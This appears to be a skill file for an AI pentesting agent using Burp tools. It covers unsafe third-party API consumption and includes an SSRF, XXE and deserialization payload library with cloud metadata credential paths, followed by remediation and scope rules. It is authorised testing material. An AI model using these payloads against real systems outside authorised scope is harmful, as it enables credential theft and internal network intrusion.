---
skill: unsafe-api-consumption
name: Unsafe API Consumption Testing
version: 1.0.0
category: api
severity: high
owasp: [API10:2023]
cwe: [CWE-918, CWE-346, CWE-295]
tags: [vapt, api, ssrf, third-party, trust, redirect]
mcp_tools: [send_http1_request, send_http2_request, get_proxy_history, get_sitemap, set_active_editor_contents, send_burp_collaborator, get_burp_collaborator_interactions]
inputs: [target, endpoints, third_party_apis]
outputs: [findings.json, poc/, evidence/]
---
# Unsafe API Consumption (API10:2023)

## Purpose
Detect unsafe consumption of third-party APIs — SSRF, trust of
external data, insecure redirect follow, weak TLS validation, missing
response validation, insufficient sanitisation of external data.

## Cross-refs
- **SSRF** — separate skill (if present in library)
- **`41-code-injection`** — deserialization of external data
- **`89-open-redirect`** — redirect follow
- **`120`/`121`/`122`** — weak TLS validation on outbound
- **`94-insecure-deserialization`** — deserialize external payload
- **`01-xml-injection`** — XXE via external XML
- **`07-nosql-injection`** — NoSQL injection via external
- **`170-unrestricted-resource-consumption`** — external API call DoS

## When to Use
Any app that calls a third-party API:
- User-configured webhook URLs
- User-configured integration endpoints (Slack, Zapier, etc.)
- URL shortener / preview
- Import from URL (avatar from URL, feed import, JSON import)
- Payment provider callbacks
- OAuth / OIDC providers
- Cloud metadata access (169.254.169.254)
- Any endpoint with a `url` / `endpoint` / `webhook` / `callback` param

## Preconditions & Signals
- Parameter accepts URL (`url`, `webhook`, `callback`, `endpoint`,
  `target`, `source`, `import`, `fetch`, `proxy`, `image`).
- Endpoint says "fetching..." or "downloading..." or "importing...".
- `Host` / `Hostname` from user.
- Integration endpoints (Slack, GitHub, etc.).
- OAuth `redirect_uri`.
- Any outbound HTTP call from server.
- Error messages show outbound fetch (`connection refused`,
  `DNS lookup failed`).

## Workflow

### Phase 0 — Identify API consumption endpoints
1. **Enumerate** via `get_proxy_history` + `get_sitemap`. Look for:
   - `?url=`, `?webhook=`, `?callback=`, `?endpoint=`, `?target=`,
     `?host=`, `?domain=`
   - `POST /api/import`, `/api/fetch`, `/api/preview`, `/api/proxy`,
     `/api/webhook/test`, `/api/integration/add`
   - Image URL (`?image_url=`, `?avatar_url=`)
   - OAuth `redirect_uri`
   - Payment `callback_url`
   - Any URL in body: `{"url": "..."}`, `{"webhook_url": "..."}`

### Phase 1 — SSRF probe (the core risk)
2. **Basic SSRF**:
   - `url=http://COLLAB/ssrf` — does server callback?
   - `url=https://COLLAB/ssrf`
   - `url=http://127.0.0.1/` — internal
   - `url=http://169.254.169.254/latest/meta-data/` — AWS metadata
   - `url=http://localhost:8080/admin` — internal admin
   - `url=http://10.0.0.1/` — internal network
3. **Protocol smuggling**:
   - `file:///etc/passwd` — file read
   - `gopher://COLLAB:80/_GET /ssrf`
   - `dict://COLLAB:11211/stat`
   - `ftp://COLLAB/ssrf`
   - `sftp://COLLAB/ssrf`
   - `ldap://COLLAB/x` (JNDI — cross-ref 38)
   - `jar:http://COLLAB/x.jar!/`
4. **Redirect follow**:
   - `url=http://COLLAB/redirect?to=http://127.0.0.1/`
   - `url=http://COLLAB/redirect?to=http://169.254.169.254/latest/meta-data/`
   - Open redirect (89) → SSRF.

### Phase 2 — SSRF bypass techniques
5. **IP encoding**:
   - `http://2130706433/` (127.0.0.1 as decimal)
   - `http://0x7f000001/` (hex)
   - `http://0177.0.0.1/` (octal)
   - `http://127.1/` (short)
   - `http://127.0.1/`
   - `http://[::1]/` (IPv6)
   - `http://[::ffff:127.0.0.1]/`
   - `http://①②⑦.⓪.⓪.①/` (unicode)
6. **DNS rebinding**:
   - Domain that resolves to internal IP.
   - `http://localtest.me/` (resolves to 127.0.0.1)
   - `http://spoofed.burpcollaborator.net` (attacker domain).
7. **Host header tricks**:
   - `http://COLLAB@127.0.0.1/` (userinfo — COLLAB as username, 127.0.0.1 as host)
   - `http://127.0.0.1@COLLAB/` (COLLAB as host)
   - `http://127.0.0.1:80@COLLAB/`
8. **Fragment / query tricks**:
   - `http://COLLAB#@127.0.0.1/`
   - `http://COLLAB?@127.0.0.1/`
9. **Scheme-less**:
   - `//127.0.0.1/`
   - `127.0.0.1/`
10. **Case / encoding**:
    - `HTTP://127.0.0.1/`
    - `http://127%2e0%2e0%2e1/`
    - `http://127%252e0%252e0%252e1/`
11. **Whitelist bypass**:
    - Subdomain: `http://127.0.0.1.target.example/` → DNS resolves to
      target.example, but... wait, `127.0.0.1.target.example` doesn't
      resolve unless attacker controls. Better: use a subdomain you
      control (`sub.target.example` via subdomain takeover).
    - Prefix match bug: `http://target.example.evil.example/`
    - Suffix match bug: `http://evil.target.example/`
    - `@` trick: `http://target.example@evil.example/`
    - Backslash: `http://evil.example\@target.example/`
    - Double-encode: `http://target.example%2eevil.example/`

### Phase 3 — Trust of external data
12. **Weak TLS validation**:
    - App calls outbound HTTPS → does it validate certificate?
    - Test: host `https://COLLAB/` with self-signed cert → callback
      received?
    - If yes → TLS validation disabled.
    - Host `https://expired.COLLAB/` (expired cert) → callback?
13. **Response validation**:
    - App fetches JSON → does it validate shape / type?
    - Malicious JSON: deeply nested, huge, wrong types.
    - XML response → XXE (cross-ref 01).
14. **Deserialization of external data**:
    - External API returns serialized object → app deserializes
      (cross-ref 94).
    - Test: serve ysoserial payload from COLLAB, see if app loads it.
15. **Redirect following**:
    - App follows 301/302 from external API.
    - Redirect → internal IP → SSRF.
    - Redirect chain: COLLAB → 127.0.0.1.
16. **Injection via external response**:
    - External API returns data rendered in HTML → XSS (cross-ref 11).
    - External API returns SQL used in query → SQLi (cross-ref 33–36).
    - External API returns URL used in redirect → open redirect (89).

### Phase 4 — Callback / webhook consumption
17. **Webhook signature validation**:
    - App receives webhook from external provider.
    - Does it validate signature? (Cross-ref `145-payment-verification-bypass`)
18. **Webhook replay** (cross-ref 151).
19. **Webhook spoofing** — send fake webhook → app trusts it?

### Phase 5 — OAuth / OIDC consumption
20. **OAuth `redirect_uri`**:
    - Open redirect (89).
    - Wildcard subdomain acceptance.
    - `redirect_uri=https://evil.example` accepted → token theft.
21. **OIDC `issuer` / `jwks_uri`**:
    - App fetches `jwks_uri` from user-controlled URL → attacker serves
      own keys → forge token.
    - `jku` abuse (cross-ref 72).
22. **SAML**:
    - XML external entity (cross-ref 01).
    - Signature validation bypass.

### Phase 6 — External import / preview
23. **Image from URL**:
    - App fetches image from user URL.
    - SSRF → internal IP.
    - SVG → XSS/XXE.
    - ImageTragick (cross-ref 76/78).
24. **CSV / JSON import**:
    - App fetches from URL.
    - SSRF.
    - Formula injection (cross-ref 76).
25. **URL preview** (Slack-like):
    - App fetches URL → parses og: tags → renders.
    - SSRF via metadata IP.
    - XSS via og: tags.

### Phase 7 — Confirm
26. **OOB confirm** — collaborator callback proves SSRF.
27. **Internal confirm** — fetch internal URL and see response (with
    caution — avoid data exfil).
28. **TLS validation confirm** — self-signed cert callback.
29. **Signature confirm** — forged webhook accepted.
30. **Evidence** — callback log, internal response, signed vs
    unsigned.

## Payload Library

**Basic SSRF**
```
url=http://COLLAB/ssrf
url=https://COLLAB/ssrf
url=http://127.0.0.1/
url=http://127.0.0.1:80/
url=http://localhost/
url=http://169.254.169.254/latest/meta-data/
url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
url=http://10.0.0.1/
url=http://192.168.1.1/
url=http://[::1]/
url=http://[::ffff:127.0.0.1]/
```

**Protocol smuggling**
```
url=file:///etc/passwd
url=file:///c:/windows/win.ini
url=gopher://COLLAB:80/_GET%20/ssrf%20HTTP/1.0%0d%0a
url=dict://COLLAB:11211/stat
url=ftp://COLLAB/ssrf
url=sftp://COLLAB/ssrf
url=ldap://COLLAB/x
url=jar:http://COLLAB/x.jar!/
```

**IP encoding bypasses**
```
url=http://2130706433/
url=http://0x7f000001/
url=http://0x7f.0.0.1/
url=http://0177.0.0.1/
url=http://127.1/
url=http://127.0.1/
url=http://127.0.0.1.nip.io/
url=http://localtest.me/
url=http://⑦f000001/
url=http://①②⑦.⓪.⓪.①/
```

**DNS rebinding**
```
url=http://7f000001.7f000001.rbndr.us/
url=http://make-127.0.0.1-rebind-127.0.0.1-rr.1u.ms/
```

**URL parser confusion**
```
url=http://COLLAB@127.0.0.1/
url=http://127.0.0.1@COLLAB/
url=http://COLLAB%40127.0.0.1/
url=http://127.0.0.1#@COLLAB/
url=http://COLLAB#@127.0.0.1/
url=http://COLLAB?@127.0.0.1/
url=http://127.0.0.1\@COLLAB/
```

**Whitelist bypass**
```
url=http://target.example.evil.example/
url=http://evil.target.example/
url=http://target.example@evil.example/
url=http://evil.example\@target.example/
url=http://target.example%2eevil.example/
url=http://target.example%252eevil.example/
```

**Case / encoding**
```
url=HTTP://127.0.0.1/
url=Http://127.0.0.1/
url=http://127%2e0%2e0%2e1/
url=http://127%252e0%252e0%252e1/
url=http%3a%2f%2f127.0.0.1%2f
```

**Scheme-less**
```
url=//127.0.0.1/
url=127.0.0.1/
url=127.0.0.1:80/
```

**Redirect follow**
```
url=http://COLLAB/redirect?to=http://127.0.0.1/
url=http://COLLAB/redirect?to=http://169.254.169.254/latest/meta-data/
```
(Use a redirect you control on collaborator.)

**TLS validation bypass**
```
url=https://COLLAB/    (self-signed cert)
url=https://expired.COLLAB/
url=https://wrong-host.COLLAB/
```
(If callback received → TLS validation disabled.)

**Deeply nested JSON from external**
```json
{"a": {"a": {"a": {"a": {"a": {"a": ...}}}}}}
```
(Send from COLLAB — if app parses, may stack overflow.)

**XXE via external XML**
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>
```
(Serve from COLLAB — app fetches XML → XXE.)

**Serialized payload from external (Java)**
```
ysoserial CommonsCollections1 payload served from COLLAB.
If app deserializes external response → RCE.
```

**Webhook spoofing**
```http
POST /api/webhook HTTP/1.1
Content-Type: application/json

{"event": "payment.success", "order_id": "1", "amount": 100}
```
(Cross-ref 145.)

**OAuth redirect_uri**
```
redirect_uri=https://evil.example/cb
redirect_uri=https://target.example.evil.example/cb
redirect_uri=https://evil.example?target.example
```

**OIDC jku / jwks_uri**
```
jku=https://COLLAB/jwks.json
jwks_uri=https://COLLAB/jwks.json
```
(Cross-ref 72.)

**Metadata endpoint — AWS**
```
url=http://169.254.169.254/latest/meta-data/
url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
url=http://169.254.169.254/latest/user-data/
url=http://169.254.169.254/latest/meta-data/hostname
```

**Metadata endpoint — GCP**
```
url=http://metadata.google.internal/computeMetadata/v1/
url=http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
```
(Requires `Metadata-Flavor: Google` header — send if SSRF supports headers.)

**Metadata endpoint — Azure**
```
url=http://169.254.169.254/metadata/instance?api-version=2021-02-01
```
(Requires `Metadata: true` header.)

**Metadata endpoint — DigitalOcean**
```
url=http://169.254.169.254/metadata/v1/
```

**Internal service probes (careful — informational)**
```
url=http://localhost:8080/admin
url=http://localhost:8080/actuator/env
url=http://localhost:6379/             (Redis — needs protocol)
url=http://localhost:9200/_cat/indices
url=http://localhost:5432/             (Postgres — needs protocol)
url=http://localhost:11211/            (Memcached)
url=http://localhost:2375/version      (Docker)
url=http://localhost:8500/v1/catalog/services  (Consul)
```
(Cap at 1-2 probes; do NOT extract data.)

## Detection & Validation
| Signal | Meaning |
|---|---|
| OOB callback from target | SSRF confirmed |
| Internal response returned | SSRF + internal access |
| Metadata response (iam/security-credentials) | Critical SSRF |
| Self-signed cert accepted | TLS validation disabled |
| Forged webhook accepted | Webhook spoofing |
| Redirect follow to internal | SSRF via redirect |
| External XML → XXE | XXE via external |
| External Java → RCE | Deserialization via external |
| OAuth redirect_uri to attacker | Token theft |

## False Positives
- App fetches URL but doesn't return response (still SSRF — can cause
  side effect via request).
- App fetches only whitelisted domains (defense).
- App blocks metadata IP (defense).
- App follows redirect only to whitelisted domain (defense).
- App rejects self-signed cert (correct).
- WAF blocks URL pattern.
- Test URL blocked by firewall rules (defense).

## Burp MCP Hooks
- `get_proxy_history` + `get_sitemap` for URL-accepting endpoints.
- `send_http1_request` for each probe.
- `set_active_editor_contents` for Repeater.
- `send_burp_collaborator` for OOB callback detection.
- `get_burp_collaborator_interactions` to confirm.
- `url_encode` for encoding bypasses.
- **Important**: collaborator URL is the OOB target. Serve payloads
  from it (XML, JSON, ysoserial) via collaborator's HTTP interaction.

## Reporting
Endpoint, param, technique (basic SSRF / protocol smuggling /
bypass / redirect / TLS / webhook spoof / external XXE / external
deserialization), payload, callback log, internal response,
impact (internal service access, cloud metadata, credential leak),
CVSS. Cross-ref SSRF skill if present.

## Remediation
- **URL allowlist** — exact match, not regex / prefix.
- **URL parsing** — parse with a strict parser; reject
  malformed; resolve DNS; verify IP.
- **Block private IPs** — 10/8, 172.16/12, 192.168/16, 169.254/16,
  127/8, ::1, fc00::/7.
- **Block metadata endpoints** — block 169.254.169.254 at network
  layer.
- **Block schemes** — only http / https. Reject file, gopher, dict,
  ftp, jar, ldap.
- **Reject redirects** — do not follow 3xx from external.
- **TLS validation** — enforce `verify=True`; reject self-signed.
- **Response validation** — validate shape, type, size.
- **No deserialization** of external data.
- **XXE** — disable external entities (cross-ref 01).
- **Timeout + size limit** on outbound calls.
- **Separate egress network** — outbound calls isolated; no metadata
  access.
- **Webhook** — signature validation (cross-ref 145).
- **OAuth** — `redirect_uri` allowlist; `state` + PKCE (cross-ref 89).
- **OIDC** — `jwks_uri` from config, not from token.
- **SAML** — signature validation.
- **Alert** on suspicious URLs.
- **Cloud**: disable instance metadata service v1 (use IMDSv2 with
  token requirement).

## Safety & Rules
- Authorized scope only.
- **Use collaborator for OOB** — do not host real internal probes.
- **Do not** extract data via SSRF — read first line only as proof
  (like `/etc/passwd` first line).
- **Do not** exfiltrate IAM credentials from metadata.
- **Do not** hit internal admin panels with destructive requests.
- **Do not** trigger real outbound fetches that cause side effects.
- Stop at proof of SSRF.
- Log every request.

## References
- OWASP API Security Top 10 2023: API10
- CWE-918 / CWE-346 / CWE-295
- OWASP: "SSRF"
- PortSwigger: "SSRF"
- "Cloud metadata SSRF" research

## Card

```markdown
---
skill: unsafe-api-consumption
card: true
full: full/171-unsafe-api-consumption.md
severity: high
---
# Unsafe API Consumption — Card

## Purpose
API10:2023 — SSRF, weak TLS, external data trust, webhook spoofing.

## Load when
- URL param: `url`, `webhook`, `callback`, `endpoint`, `image_url`
- Import / fetch / preview / proxy endpoints
- OAuth / OIDC / SAML
- Webhook receiver
- External API call from server

## Signals
- `?url=http://COLLAB/ssrf` → callback?
- `file://`, `gopher://`, `ldap://` accepted
- `http://169.254.169.254/` reachable
- Self-signed cert accepted (TLS disabled)
- Redirect follow to internal
- Forged webhook accepted

## Top payloads
| Attack | Payload |
|---|---|
| Basic SSRF | `?url=http://COLLAB/ssrf` |
| Internal | `?url=http://127.0.0.1/` |
| Metadata | `?url=http://169.254.169.254/latest/meta-data/` |
| File read | `?url=file:///etc/passwd` |
| IP bypass | `?url=http://2130706433/` (127.0.0.1) |
| Whitelist | `?url=http://target.example.evil.example/` |
| Redirect | `?url=http://COLLAB/redirect?to=http://127.0.0.1/` |
| TLS test | `?url=https://COLLAB/` (self-signed) |
| Webhook spoof | `POST /webhook {"event":"payment.success",...}` |

## MCP tools
`send_http1_request`, `set_active_editor_contents`,
`send_burp_collaborator` (OOB), `get_burp_collaborator_interactions`.

## Confirmed when
- OOB callback received → SSRF
- Internal response (127.0.0.1, metadata) → critical
- Self-signed cert accepted → TLS disabled
- Forged webhook accepted → spoofing

## Cross-refs
- SSRF skill (if present)
- 89 redirect · 145 payment verify · 01 XML
- 94 deserialization · 72 JWT (jku)
```